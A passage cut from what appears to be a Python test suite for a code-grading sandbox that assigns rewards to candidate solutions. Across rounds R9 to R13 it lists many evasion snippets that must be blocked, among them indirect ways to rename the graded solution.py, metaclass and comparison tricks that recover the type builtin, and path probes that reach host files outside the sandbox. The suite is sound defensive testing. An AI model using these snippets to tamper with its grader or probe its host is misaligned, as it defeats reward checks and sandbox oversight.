            + "        and Path('solution.py').is_mount() is False\n"
            "        and datetime.date(2024, 1, 2).replace(year=2025).year == 2025\n"
            "    )\n"
        )
        ok_b, reason_b = probe_sandbox.validate_code_ast(benign_code)
        self.assertTrue(ok_b, f"Unexpectedly blocked benign R9 control: {reason_b}")
        res_b = probe_sandbox.execute_candidate(
            benign_code,
            "import unittest\nfrom solution import run_benign\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(run_benign())\n",
        )
        self.assertEqual(res_b.status, "PASSED", f"stderr={res_b.stderr}\nstdout={res_b.stdout}")
        self.assertEqual(res_b.reward, 1.0)

    def test_r10_challenger_r9_vectors_and_communicate_partial_output(self):
        from unittest.mock import patch, MagicMock
        import subprocess as _sp

        probe_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        bypass_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        bypass_sandbox.validate_code_ast = lambda _code: (True, None)  # type: ignore[method-assign]

        # 1. Challenger R9 #2 & Reviewer R9 AST vectors blocked
        ast_vectors = [
            (
                "c_assign_g_type_replace",
                "from pathlib import Path\ndef g(x, y): return x.replace(y, 'renamed.py')\ndef probe():\n    c = type(Path('solution.py'))\n    return g(c, Path('solution.py'))\n",
            ),
            (
                "dict_with_segments_replace",
                "from pathlib import Path\ndef probe():\n    p = Path('solution.py').with_segments('solution.py')\n    d = {}\n    d['c'] = type(p)\n    return d['c'].replace(p, 'renamed_ws.py')\n",
            ),
            (
                "g_type_relative_to_replace",
                "from pathlib import Path\ndef g(x, y): return x.replace(y, 'renamed_rt.py')\ndef probe(): return g(type(Path('solution.py').relative_to('.')), Path('solution.py'))\n",
            ),
            (
                "walrus_g_type_replace",
                "from pathlib import Path\ndef g(x, y): return x.replace(y, 'renamed_w.py')\ndef probe(): return g(type(x := Path('solution.py')), Path('solution.py'))\n",
            ),
            (
                "walrus_path_replace",
                "from pathlib import Path\ndef probe(): return (x := Path('solution.py')).replace('renamed_w2.py')\n",
            ),
            (
                "reviewer_h_replace_C_mk",
                "from pathlib import Path\nclass C:\n    def mk(self): return Path('solution.py')\ndef h(): return type(Path('a'))\ndef probe(): return h().replace(C().mk(), 'x.py')\n",
            ),
            (
                "reviewer_h_replace_c_inst_mk",
                "from pathlib import Path\nclass C:\n    def mk(self): return Path('solution.py')\ndef h(): return type(Path('a'))\ndef probe():\n    c = C()\n    return h().replace(c.mk(), 'x.py')\n",
            ),
        ]
        dummy_test = "import unittest\nclass T(unittest.TestCase):\n    def test_x(self): pass\n"
        for label, code in ast_vectors:
            ok, reason = probe_sandbox.validate_code_ast(code)
            self.assertFalse(ok, f"Expected R10 AST vector '{label}' to be blocked, got ok=True")
            self.assertTrue(bool(reason), f"Expected reason for '{label}'")
            res = probe_sandbox.execute_candidate(code, dummy_test)
            self.assertEqual(res.status, "SECURITY_BLOCKED", f"Expected SECURITY_BLOCKED for '{label}', got {res.status}")
            self.assertEqual(res.reward, 0.0)

        # Benign str.strip() / str.join() / Path.relative_to() controls must still pass
        benign_code = (
            "from pathlib import Path\n"
            "class Helper:\n"
            "    def strip(self):\n"
            "        return Path('a')\n"
            "def run_benign() -> bool:\n"
            "    s = '  hello  '.strip().replace('hello', 'world')\n"
            "    j = ','.join(['a', 'b']).replace('a', 'c')\n"
            "    rel = Path('a/b').relative_to('a').as_posix()\n"
            "    return s == 'world' and j == 'c,b' and rel == 'b'\n"
        )
        ok_b, reason_b = probe_sandbox.validate_code_ast(benign_code)
        self.assertTrue(ok_b, f"Unexpectedly blocked benign R10 control: {reason_b}")
        res_b = probe_sandbox.execute_candidate(
            benign_code,
            "import unittest\nfrom solution import run_benign\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(run_benign())\n",
        )
        self.assertEqual(res_b.status, "PASSED", f"stderr={res_b.stderr}\nstdout={res_b.stdout}")
        self.assertEqual(res_b.reward, 1.0)

        # 2. Challenger R9 #1 & #3: os.path.isdir(s=...), keyword path probes, genericpath & posixpath
        with tempfile.TemporaryDirectory() as outer_dir:
            outer_existing = os.path.join(outer_dir, "r10_outer_existing.txt")
            with open(outer_existing, "w", encoding="utf-8") as f:
                f.write("HOST_SECRET_R10")
            outer_missing = os.path.join(outer_dir, "r10_outer_missing.txt")

            kw_probes = [
                ("isdir_s_outer_dir", f"import os\ndef go(): return os.path.isdir(s={outer_dir!r})\n"),
                ("isdir_s_outer_file", f"import os\ndef go(): return os.path.isdir(s={outer_existing!r})\n"),
                ("isdir_s_outer_missing", f"import os\ndef go(): return os.path.isdir(s={outer_missing!r})\n"),
                ("exists_kw_path", f"import os\ndef go(): return os.path.exists(path={outer_existing!r})\n"),
                ("isfile_kw_path", f"import os\ndef go(): return os.path.isfile(path={outer_existing!r})\n"),
                ("getsize_kw_filename", f"import os\ndef go(): return os.path.getsize(filename={outer_existing!r})\n"),
                ("samefile_kw", f"import os\ndef go(): return os.path.samefile(f1='solution.py', f2={outer_existing!r})\n"),
                ("sameopenfile_kw", "import os\ndef go(): return os.path.sameopenfile(fp1=0, fp2=0)\n"),
                ("genericpath_sameopenfile", "import genericpath\ndef go(): return genericpath.sameopenfile(0, 0)\n"),
                ("posixpath_sameopenfile", "import posixpath\ndef go(): return posixpath.sameopenfile(0, 0)\n"),
                ("genericpath_isdir_s", f"import genericpath\ndef go(): return genericpath.isdir(s={outer_dir!r})\n"),
                ("posixpath_isdir_s", f"import posixpath\ndef go(): return posixpath.isdir(s={outer_dir!r})\n"),
                ("genericpath_exists", f"import genericpath\ndef go(): return genericpath.exists({outer_existing!r})\n"),
                ("posixpath_realpath", f"import posixpath\ndef go(): return posixpath.realpath({outer_existing!r})\n"),
            ]
            for label, probe_code in kw_probes:
                for sb_name, sb in (("unmocked", probe_sandbox), ("mocked_ast", bypass_sandbox)):
                    res = sb.execute_candidate(
                        probe_code,
                        "import unittest\nfrom solution import go\nclass T(unittest.TestCase):\n    def test_c(self):\n        self.assertIsNotNone(go())\n",
                    )
                    self.assertNotEqual(res.status, "PASSED", f"Expected {sb_name} {label} blocked, got PASSED")
                    self.assertEqual(res.reward, 0.0)
                    combined = f"{res.stdout}\n{res.stderr}\n{res.error_message or ''}"
                    self.assertIn("PermissionError", combined, f"Expected PermissionError for {sb_name} {label}, got: {combined}")

            # Flip.__fspath__() with os.path.isdir(s=Flip(...)) must invoke __fspath__ exactly once
            flip_kw_code = (
                "import os\n"
                "class Flip:\n"
                "    def __init__(self, first, second):\n"
                "        self.first = first\n"
                "        self.second = second\n"
                "        self.n = 0\n"
                "    def __fspath__(self):\n"
                "        self.n += 1\n"
                "        return self.first if self.n == 1 else self.second\n"
                f"def check():\n"
                f"    fl = Flip('solution.py', {outer_dir!r})\n"
                f"    val = os.path.isdir(s=fl)\n"
                f"    return (val is False) and (fl.n == 1)\n"
            )
            res_flip = probe_sandbox.execute_candidate(
                flip_kw_code,
                "import unittest\nfrom solution import check\nclass T(unittest.TestCase):\n    def test_f(self): self.assertTrue(check())\n",
            )
            self.assertEqual(res_flip.status, "PASSED", f"stderr={res_flip.stderr}\nstdout={res_flip.stdout}")
            self.assertEqual(res_flip.reward, 1.0)

        # 3. Auditor R9: proc.communicate(timeout=5.0) TimeoutExpired preserves partial stdout/stderr
        fake_proc = MagicMock()
        fake_proc._handle = 0
        fake_proc.poll.side_effect = [0, None, 1]
        fake_proc.returncode = 1
        fake_proc.communicate.side_effect = [
            _sp.TimeoutExpired(
                cmd="python",
                timeout=5.0,
                output=b"partial stdout line\n",
                stderr=b"PermissionError: preserved diagnostic\n",
            ),
            ("", ""),
        ]
        sb_drain = VerificationSandbox(default_timeout=1.0)
        with patch("subprocess.Popen", return_value=fake_proc):
            res_drain = sb_drain.execute_candidate("def x(): return 1\n", dummy_test)
        self.assertIn("partial stdout line", res_drain.stdout)
        self.assertIn("PermissionError: preserved diagnostic", res_drain.stderr)
        self.assertEqual(res_drain.status, "FAILED")
        self.assertEqual(res_drain.reward, 0.0)

    def test_r11_challenger_r10_vectors_blocked(self):
        probe_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        bypass_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        bypass_sandbox.validate_code_ast = lambda _code: (True, None)  # type: ignore[method-assign]

        # 1. Challenger R10 #1 & Reviewer R10 Note 1: bool-as-int fd keyword bypasses
        bool_kw_probes = [
            ("exists_path_false", "import os\ndef go(): return os.path.exists(path=False)\n", False),
            ("isdir_s_false", "import os\ndef go(): return os.path.isdir(s=False)\n", False),
            ("isdir_s_true", "import os\ndef go(): return os.path.isdir(s=True)\n", False),
            ("sameopenfile_fp_false", "import os\ndef go(): return os.path.sameopenfile(fp1=False, fp2=False)\n", False),
            ("sameopenfile_fp_true", "import os\ndef go(): return os.path.sameopenfile(fp1=True, fp2=True)\n", False),
            ("genericpath_sameopenfile_false", "import genericpath\ndef go(): return genericpath.sameopenfile(fp1=False, fp2=False)\n", False),
            ("os_stat_path_false", "import os\ndef go(): return os.stat(path=False).st_mode >= 0\n", True),
        ]
        for label, probe_code, mocked_only in bool_kw_probes:
            targets = (("mocked_ast", bypass_sandbox),) if mocked_only else (("unmocked", probe_sandbox), ("mocked_ast", bypass_sandbox))
            for sb_name, sb in targets:
                res = sb.execute_candidate(
                    probe_code,
                    "import unittest\nfrom solution import go\nclass T(unittest.TestCase):\n    def test_c(self):\n        self.assertIsNotNone(go())\n",
                )
                self.assertEqual(res.status, "FAILED", f"Expected {sb_name} {label} FAILED, got {res.status}\nstdout={res.stdout}\nstderr={res.stderr}")
                self.assertEqual(res.reward, 0.0)
                combined = f"{res.stdout}\n{res.stderr}\n{res.error_message or ''}"
                self.assertIn("PermissionError", combined, f"Expected PermissionError for {sb_name} {label}, got: {combined}")

        # 2. Challenger R10 #2 & Reviewer R10 Note 2: comprehension / container / match / for / method-shadowing AST vectors
        ast_vectors = [
            (
                "B1_listcomp_replace",
                "from pathlib import Path\ndef probe():\n    return [type(Path('a')) for _ in [1]][0].replace([Path('solution.py') for _ in [1]][0], 'renamed_b1.py')\n",
            ),
            (
                "genexp_replace",
                "from pathlib import Path\ndef probe():\n    return next(type(Path('a')) for _ in [1]).replace(next(Path('solution.py') for _ in [1]), 'renamed_gen.py')\n",
            ),
            (
                "setcomp_replace",
                "from pathlib import Path\ndef probe():\n    return list({type(Path('a')) for _ in [1]})[0].replace(list({Path('solution.py') for _ in [1]})[0], 'renamed_set.py')\n",
            ),
            (
                "dictcomp_replace",
                "from pathlib import Path\ndef probe():\n    return {0: type(Path('a')) for _ in [1]}[0].replace({0: Path('solution.py') for _ in [1]}[0], 'renamed_dc.py')\n",
            ),
            (
                "B2_dict_sub_replace",
                "from pathlib import Path\ndef probe():\n    d = {}\n    d['t'] = type(Path('a'))\n    d['p'] = Path('solution.py')\n    return d['t'].replace(d['p'], 'renamed_b2.py')\n",
            ),
            (
                "split_dict_sub_replace",
                "from pathlib import Path\ndef probe():\n    d1 = {}\n    d1['c'] = type(Path('solution.py'))\n    d2 = {}\n    d2['p'] = Path('solution.py')\n    return d1['c'].replace(d2['p'], 'renamed_d2.py')\n",
            ),
            (
                "B3_match_replace",
                "from pathlib import Path\ndef probe():\n    match (type(Path('a')), Path('solution.py')):\n        case (t, p):\n            return t.replace(p, 'renamed_b3.py')\n",
            ),
            (
                "B4_for_unpack_replace",
                "from pathlib import Path\ndef probe():\n    for t, p in [(type(Path('a')), Path('solution.py'))]:\n        return t.replace(p, 'renamed_b4.py')\n",
            ),
            (
                "B5_benign_method_name_strip",
                "from pathlib import Path\nclass Helper:\n    def strip(self):\n        return Path('solution.py')\ndef mk():\n    return Helper()\ndef probe():\n    d = {}\n    d['t'] = type(Path('a'))\n    return d['t'].replace(mk().strip(), 'renamed_b5.py')\n",
            ),
            (
                "B5_pure_mk_strip_replace",
                "from pathlib import Path\nclass Helper:\n    def strip(self):\n        return Path('solution.py')\ndef mk():\n    return Helper()\ndef probe():\n    return mk().strip().replace('renamed_b5_pure.py')\n",
            ),
            (
                "B5_pure_mk_strip_arg_replace",
                "from pathlib import Path\nclass Helper:\n    def strip(self):\n        return Path('solution.py')\ndef mk():\n    return Helper()\ndef probe():\n    return 'a'.replace(mk().strip(), 'b')\n",
            ),
            (
                "B6_listcomp_g_type",
                "from pathlib import Path\ndef g(x, y): return x.replace(y, 'renamed_b6.py')\ndef probe():\n    return g([type(Path('a')) for _ in [1]][0], [Path('solution.py') for _ in [1]][0])\n",
            ),
            (
                "type_alias_on_path",
                "from pathlib import Path\ndef probe():\n    t_fn = type\n    return t_fn(Path('a'))\n",
            ),
            (
                "type_path_in_compare",
                "from pathlib import Path\ndef probe():\n    return type(Path('a')) is object\n",
            ),
        ]
        dummy_test = "import unittest\nclass T(unittest.TestCase):\n    def test_x(self): pass\n"
        for label, code in ast_vectors:
            ok, reason = probe_sandbox.validate_code_ast(code)
            self.assertFalse(ok, f"Expected R11 AST vector '{label}' to be blocked, got ok=True")
            self.assertTrue(bool(reason), f"Expected reason for '{label}'")
            res = probe_sandbox.execute_candidate(code, dummy_test)
            self.assertEqual(res.status, "SECURITY_BLOCKED", f"Expected SECURITY_BLOCKED for '{label}', got {res.status}")
            self.assertEqual(res.reward, 0.0)

        # 3. Benign controls must continue to pass
        benign_code = (
            "import os, datetime\n"
            "from pathlib import Path, PurePath\n"
            "class Helper:\n"
            "    def strip(self):\n"
            "        return Path('a')\n"
            "def run_benign() -> bool:\n"
            "    comp_stripped = [x.strip() for x in [' a ', ' b ']]\n"
            "    d = {'s': 'abc'}\n"
            "    d_rep = d['s'].replace('a', 'b')\n"
            "    for_items = []\n"
            "    for k, v in [('a', 'b'), ('a', 'c')]:\n"
            "        for_items.append(k.replace('a', v))\n"
            "    match_res = ''\n"
            "    match ('a', 'b'):\n"
            "        case (x, y):\n"
            "            match_res = x.replace('a', y)\n"
            "    t_ok = type(1) is int\n"
            "    s_strip = '  hello  '.strip().replace('hello', 'world')\n"
            "    s_join = ','.join(['a', 'b']).replace('a', 'c')\n"
            "    p_rel = Path('a/b').relative_to('a').as_posix()\n"
            "    p_str = str(Path('a/b')).replace('a', 'c')\n"
            "    j_str = os.path.join('a', 'b').replace('a', 'c')\n"
            + (
                "    cnt_str = 'hello'.replace('l', 'x', count=1)\n"
                if sys.version_info >= (3, 13)
                else "    cnt_str = 'hello'.replace('l', 'x', 1)\n"
            )
            + "    dt_ok = datetime.date(2024, 1, 2).replace(year=2025).year == 2025\n"
            "    return (\n"
            "        comp_stripped == ['a', 'b']\n"
            "        and d_rep == 'bbc'\n"
            "        and for_items == ['b', 'c']\n"
            "        and match_res == 'b'\n"
            "        and t_ok\n"
            "        and isinstance(Path('a'), Path)\n"
            "        and issubclass(Path, PurePath)\n"
            "        and s_strip == 'world'\n"
            "        and s_join == 'c,b'\n"
            "        and p_rel == 'b'\n"
            "        and 'c' in p_str\n"
            "        and 'c' in j_str\n"
            "        and cnt_str == 'hexlo'\n"
            "        and dt_ok\n"
            "    )\n"
        )
        ok_b, reason_b = probe_sandbox.validate_code_ast(benign_code)
        self.assertTrue(ok_b, f"Unexpectedly blocked benign R11 control: {reason_b}")
        res_b = probe_sandbox.execute_candidate(
            benign_code,
            "import unittest\nfrom solution import run_benign\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(run_benign())\n",
        )
        self.assertEqual(res_b.status, "PASSED", f"stderr={res_b.stderr}\nstdout={res_b.stdout}")
        self.assertEqual(res_b.reward, 1.0)

    def test_r12_challenger_r11_vectors_blocked(self):
        probe_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        ast_vectors = [
            (
                "N1_boolop_type_path",
                "from pathlib import Path\ndef probe():\n    t = 0 or type\n    p = 0 or Path('solution.py')\n    return t(p).replace(p, 'renamed_n1.py')\n",
            ),
            (
                "N1b_boolop_inline",
                "from pathlib import Path\ndef probe():\n    return (0 or type)(0 or Path('solution.py')).replace(0 or Path('solution.py'), 'renamed_n1b.py')\n",
            ),
            (
                "N2_attr_type_and_path",
                "from pathlib import Path\nclass Box:\n    pass\ndef probe():\n    b = Box()\n    b.t = type\n    b.p = Path('solution.py')\n    c = b.t(b.p)\n    return c.replace(b.p, 'renamed_n2.py')\n",
            ),
            (
                "N6_defarg_type_path",
                "from pathlib import Path\ndef probe(t=type, p=Path('solution.py')):\n    return t(p).replace(p, 'renamed_n6.py')\n",
            ),
            (
                "N10_helper_strip_via_dict_get",
                "from pathlib import Path\nclass Helper:\n    def strip(self):\n        return Path('solution.py')\ndef probe():\n    d = {'h': Helper()}\n    t = 0 or type\n    return t(d.get('h').strip()).replace(d.get('h').strip(), 'renamed_n10.py')\n",
            ),
            (
                "3arg_type_boolop",
                "def probe():\n    return (0 or type)('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "3arg_type_attr",
                "class B:\n    pass\ndef probe():\n    b = B()\n    b.t = type\n    return b.t('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "N3_compare_eq_capture_attr",
                "from pathlib import Path\nclass Trap:\n    def __init__(self):\n        self.p = Path('solution.py')\n    def __eq__(self, other):\n        self.t = other\n        return True\ndef probe():\n    tr = Trap()\n    _ = (type(tr.p) == tr)\n    return tr.t.replace(tr.p, 'renamed_n3.py')\n",
            ),
            (
                "N4_compare_in_dict_get",
                "from pathlib import Path\nclass Trap:\n    def __contains__(self, other):\n        self.t = other\n        return True\ndef probe():\n    d = {'p': Path('solution.py')}\n    tr = Trap()\n    _ = (type(d.get('p')) in tr)\n    return tr.t.replace(d.get('p'), 'renamed_n4.py')\n",
            ),
            (
                "N5_with_as_enter_path",
                "from pathlib import Path\nclass Ctx:\n    def __enter__(self):\n        return Path('solution.py')\n    def __exit__(self, *a):\n        return False\nclass Trap:\n    def __eq__(self, other):\n        self.t = other\n        return True\ndef probe():\n    tr = Trap()\n    with Ctx() as p:\n        _ = (type(p) == tr)\n        return tr.t.replace(p, 'renamed_n5.py')\n",
            ),
            (
                "boolop_builtins_type",
                "import builtins\ndef probe():\n    return (0 or builtins.type)(1)\n",
            ),
            (
                "boolop_bare_builtins_type",
                "def probe():\n    return 0 or builtins.type\n",
            ),
            (
                "compare_neq_trap",
                "class Trap:\n    def __ne__(self, other):\n        self.t = other\n        return True\ndef probe():\n    tr = Trap()\n    return type(1) != tr\n",
            ),
            (
                "shadowed_int_trap",
                "class Trap:\n    def __eq__(self, other):\n        self.t = other\n        return True\ndef probe():\n    int = Trap()\n    return type(1) == int\n",
            ),
            (
                "compare_eq_bare_type_trap",
                "class Trap:\n    def __eq__(self, other):\n        self.t = other\n        return True\ndef probe():\n    tr = Trap()\n    return tr == type\n",
            ),
            (
                "compare_is_boolop_type",
                "def probe():\n    return type(1) is (0 or type)\n",
            ),
        ]
        dummy_test = "import unittest\nclass T(unittest.TestCase):\n    def test_x(self): pass\n"
        for label, code in ast_vectors:
            ok, reason = probe_sandbox.validate_code_ast(code)
            self.assertFalse(ok, f"Expected R12 AST vector '{label}' to be blocked, got ok=True")
            self.assertTrue(bool(reason), f"Expected reason for '{label}'")
            res = probe_sandbox.execute_candidate(code, dummy_test)
            self.assertEqual(res.status, "SECURITY_BLOCKED", f"Expected SECURITY_BLOCKED for '{label}', got {res.status}")
            self.assertEqual(res.reward, 0.0)

        # Benign controls must pass AST validation and execute cleanly
        benign_code = (
            "class Box:\n"
            "    pass\n"
            "def f(x='abc'):\n"
            "    return x.replace('a', 'b')\n"
            "def typed_fn(x: type) -> int:\n"
            "    return 1 if isinstance(x, type) else 0\n"
            "def run_benign() -> bool:\n"
            "    b = Box()\n"
            "    b.x = 'abc'\n"
            "    return (\n"
            "        (type(1) is int)\n"
            "        and (type(1) is not str)\n"
            "        and (type(1) == type(2))\n"
            "        and (type(1) in (int, str))\n"
            "        and (type(int) is type)\n"
            "        and ((type(1) is type) is False)\n"
            "        and (type(1) == int)\n"
            "        and ((type(1) == (int | str)) is False)\n"
            "        and any(type(x) is int for x in [1, 2])\n"
            "        and ((0 or 'hello') == 'hello')\n"
            "        and (b.x.replace('a', 'b') == 'bbc')\n"
            "        and (f() == 'bbc')\n"
            "        and (typed_fn(int) == 1)\n"
            "    )\n"
        )
        ok_b, reason_b = probe_sandbox.validate_code_ast(benign_code)
        self.assertTrue(ok_b, f"Unexpectedly blocked benign R12 control: {reason_b}")
        res_b = probe_sandbox.execute_candidate(
            benign_code,
            "import unittest\nfrom solution import run_benign\nclass T(unittest.TestCase):\n    def test_ok(self):\n        self.assertTrue(run_benign())\n",
        )
        self.assertEqual(res_b.status, "PASSED", f"stderr={res_b.stderr}\nstdout={res_b.stdout}")
        self.assertEqual(res_b.reward, 1.0)

    def test_r13_structural_and_runtime_closure(self):
        probe_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        # 1. Layer 1 AST closure: all 10 Challenger R12 vectors + Explorer 2 new vectors
        ast_vectors = [
            (
                "r12_sub_path",
                "from pathlib import Path\nclass Trap:\n    def __getitem__(self, item): self.cls = item; return int\ndef gen(): yield Path('solution.py')\ndef probe():\n    tr = Trap(); _ = isinstance(1, tr[Path]); p = next(gen()); tr.cls.replace(p, 'r13_1.py')\n    return Path('r13_1.py').exists()\n",
            ),
            (
                "r12_bitor_pathlib_path",
                "import pathlib\nclass Trap:\n    def __ror__(self, o): self.cls = o; return int\nclass Box:\n    def __init__(self, p): self.p = p\ndef probe():\n    tr = Trap(); _ = isinstance(1, pathlib.Path | tr); b = Box(pathlib.Path('solution.py'))\n    tr.cls.replace(getattr(b, 'p'), 'r13_2.py')\n    return pathlib.Path('r13_2.py').exists()\n",
            ),
            (
                "r12_issubclass_bitor_path",
                "from pathlib import Path\nclass Trap:\n    def __ror__(self, o): self.cls = o; return object\ndef probe():\n    tr = Trap(); _ = issubclass(int, Path | tr); h = [Path('solution.py')]\n    tr.cls.replace(h[0], 'r13_3.py')\n    return Path('r13_3.py').exists()\n",
            ),
            (
                "r12_sub_type",
                "from pathlib import Path\nclass Trap:\n    def __getitem__(self, item): self.t = item; return int\nclass H:\n    def __getitem__(self, k): return Path('solution.py')\ndef probe():\n    tr = Trap(); _ = isinstance(1, tr[type]); p = H()[0]; tr.t(p).replace(p, 'r13_4.py')\n    return Path('r13_4.py').exists()\n",
            ),
            (
                "r12_bitor_type_3arg",
                "class Trap:\n    def __ror__(self, o): self.t = o; return int\ndef probe():\n    tr = Trap(); _ = isinstance(1, type | tr); return tr.t('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "r12_except_sub_type",
                "class Trap:\n    def __getitem__(self, item): self.t = item; return ValueError\ndef probe():\n    tr = Trap()\n    try:\n        raise ValueError('x')\n    except tr[type]:\n        pass\n    return tr.t('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "r12_except_star_sub_type",
                "class Trap:\n    def __getitem__(self, item): self.t = item; return ValueError\ndef probe():\n    tr = Trap()\n    try:\n        raise ExceptionGroup('g', [ValueError('x')])\n    except* tr[type]:\n        pass\n    return tr.t('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "r12_abcmeta_3arg",
                "from abc import ABCMeta\ndef probe():\n    return ABCMeta('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "r12_abcmeta_cmp_eq",
                "from abc import ABCMeta\nfrom pathlib import Path\ncap = []\nclass Meta(ABCMeta):\n    def __eq__(cls, o): cap.append(o); return True\nclass C(metaclass=Meta): pass\nclass Box:\n    @property\n    def p(self): return Path('solution.py')\ndef probe():\n    b = Box(); _ = (type(b.p) == type(C())); cap[0].replace(getattr(b, 'p'), 'r13_9.py')\n    return Path('r13_9.py').exists()\n",
            ),
            (
                "r12_abcmeta_cmp_in",
                "from abc import ABCMeta\nfrom pathlib import Path\ncap = []\nclass Meta(ABCMeta):\n    def __eq__(cls, o): cap.append(o); return True\nclass C(metaclass=Meta): pass\nclass Box:\n    @property\n    def p(self): return Path('solution.py')\ndef probe():\n    b = Box(); _ = (type(b.p) in (int, type(C()))); cap[0].replace(getattr(b, 'p'), 'r13_10.py')\n    return Path('r13_10.py').exists()\n",
            ),
            (
                "collections_abc_abcmeta",
                "from collections.abc import ABCMeta\ndef probe():\n    return ABCMeta('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "numbers_abcmeta",
                "from numbers import ABCMeta\ndef probe():\n    return ABCMeta('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "enum_meta_and_type",
                "from enum import EnumMeta, EnumType\ndef probe():\n    return (EnumMeta, EnumType)\n",
            ),
            (
                "class_metaclass_kw",
                "def fn(n, b, ns): return type(n, b, ns)\nclass C(metaclass=fn): pass\ndef probe(): return True\n",
            ),
            (
                "issubclass_path_myabc_hook",
                "from abc import ABC\nfrom pathlib import Path\ncap = []\nclass MyABC(ABC):\n    @classmethod\n    def __subclasshook__(cls, C): cap.append(C); return True\ndef probe():\n    return issubclass(Path, MyABC)\n",
            ),
            (
                "type_subscript_generic_alias",
                "def f(x: type[int]):\n    return x\ndef probe():\n    return type[int]('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "type_alias_value_args",
                "from pathlib import Path\ntype T = list[Path]\ndef probe():\n    return T.__value__.__args__\n",
            ),
            (
                "func_annotate_dunder",
                "from pathlib import Path\ndef f(x: Path):\n    return x\ndef probe():\n    return f.__annotate__(1)\n",
            ),
            (
                "typing_get_args_origin",
                "from typing import get_args, get_origin\ndef probe():\n    return (get_args, get_origin)\n",
            ),
        ]
        dummy_test = "import unittest\nclass T(unittest.TestCase):\n    def test_x(self): pass\n"
        for label, code in ast_vectors:
            ok, reason = probe_sandbox.validate_code_ast(code)
            self.assertFalse(ok, f"Expected R13 AST vector '{label}' to be blocked, got ok=True")
            self.assertTrue(bool(reason), f"Expected reason for '{label}'")
            res = probe_sandbox.execute_candidate(code, dummy_test)
            self.assertEqual(res.status, "SECURITY_BLOCKED", f"Expected SECURITY_BLOCKED for '{label}', got {res.status}")
            self.assertEqual(res.reward, 0.0)

        # 2. Layer 2 runtime capability closure with mocked AST validator
        bypass_sandbox = VerificationSandbox(default_timeout=90.0 if self.low_ram else 20.0)
        bypass_sandbox.validate_code_ast = lambda _c: (True, None)
        runtime_vectors = ast_vectors[:10] + [
            (
                "make_dataclass_abcmeta",
                "from abc import ABCMeta\nfrom dataclasses import make_dataclass\ndef probe():\n    M = make_dataclass('M', [], bases=(ABCMeta,))\n    return M('Dyn', (), {'x': 42})().x == 42\n",
            ),
            (
                "functools_partial_type",
                "import functools\ndef probe():\n    return functools.partial(type, 'Dyn', (), {'x': 42})()().x == 42\n",
            ),
            (
                "os_replace_solution",
                "import os\ndef probe():\n    os.replace('solution.py', 'r13_os.py')\n    return True\n",
            ),
        ]
        runtime_test = (
            "import os\n"
            "import unittest\n"
            "from solution import probe\n"
            "class T(unittest.TestCase):\n"
            "    def test_p(self):\n"
            "        try:\n"
            "            self.assertTrue(bool(probe()))\n"
            "        finally:\n"
            "            if not os.path.exists('solution.py'):\n"
            "                raise RuntimeError('solution.py was modified/removed!')\n"
        )
        for label, code in runtime_vectors:
            res = bypass_sandbox.execute_candidate(code, runtime_test)
            combined = (res.stdout or "") + "\n" + (res.stderr or "")
            self.assertEqual(
                res.status,
                "FAILED",
                f"Expected Layer 2 runtime block FAILED for '{label}', got {res.status}\n{combined}",
            )
            self.assertEqual(res.reward, 0.0, f"Expected reward 0.0 for '{label}'")
            self.assertIn(
                "PermissionError",
                combined,
                f"Expected PermissionError for '{label}', got:\n{combined}",
            )

        # 3. Benign controls must pass both AST validation and runtime execution
        benign_code = (
            "import abc\n"
            "import collections\n"
            "import dataclasses\n"
            "import enum\n"
            "from pathlib import Path, PurePath\n"
            "from typing import Optional, Union, Callable, Protocol, NamedTuple, TypedDict\n"
            "class MyClass:\n"
            "    pass\n"
            "class MyNode:\n"
            "    pass\n"
            "class Box:\n"
            "    pass\n"
            "class MyABC(abc.ABC):\n"
            "    @abc.abstractmethod\n"
            "    def val(self) -> int: ...\n"
            "class ConcreteABC(MyABC):\n"
            "    def val(self) -> int:\n"
            "        return 7\n"
            "class Color(enum.Enum):\n"
            "    RED = 1\n"
            "DynColor = enum.Enum('DynColor', ['BLUE', 'GREEN'])\n"
            "@dataclasses.dataclass\n"
            "class Item:\n"
            "    n: int\n"
            "class MyProto(Protocol):\n"
            "    def val(self) -> int: ...\n"
            "class MyNT(NamedTuple):\n"
            "    x: int\n"
            "class MyTD(TypedDict):\n"
            "    k: str\n"
            "Pair = collections.namedtuple('Pair', ['a', 'b'])\n"
            "def typed_annotations(\n"
            "    a: list[int],\n"
            "    b: dict[str, int],\n"
            "    c: int | str,\n"
            "    d: Path | None,\n"
            "    e: tuple[int, ...],\n"
            "    f: Optional[int],\n"
            "    g: Union[MyClass, Path],\n"
            "    h: Callable[[int, str], bool],\n"
            "    i: MyNode | None,\n"
            ") -> MyNode | None:\n"
            "    return i\n"
            "def run_benign() -> bool:\n"
            "    box = Box()\n"
            "    box.x = 'abc'\n"
            "    caught = False\n"
            "    try:\n"
            "        raise ValueError('ok')\n"
            "    except (ValueError, OSError):\n"
            "        caught = True\n"
            "    return (\n"
            "        caught\n"
            "        and issubclass(Path, PurePath)\n"
            "        and isinstance(Path('a'), Path | str)\n"
            "        and (type(1) is int)\n"
            "        and (type(1) is not str)\n"
            "        and (type(1) == int)\n"
            "        and (type(1) in (int, str))\n"
            "        and ((type(1) == (int | str)) is False)\n"
            "        and (type(1) == type(2))\n"
            "        and (type(int) is type)\n"
            "        and isinstance(int, type)\n"
            "        and ConcreteABC().val() == 7\n"
            "        and Color.RED.value == 1\n"
            "        and DynColor.BLUE.value == 1\n"
            "        and Item(3).n == 3\n"
            "        and MyNT(4).x == 4\n"
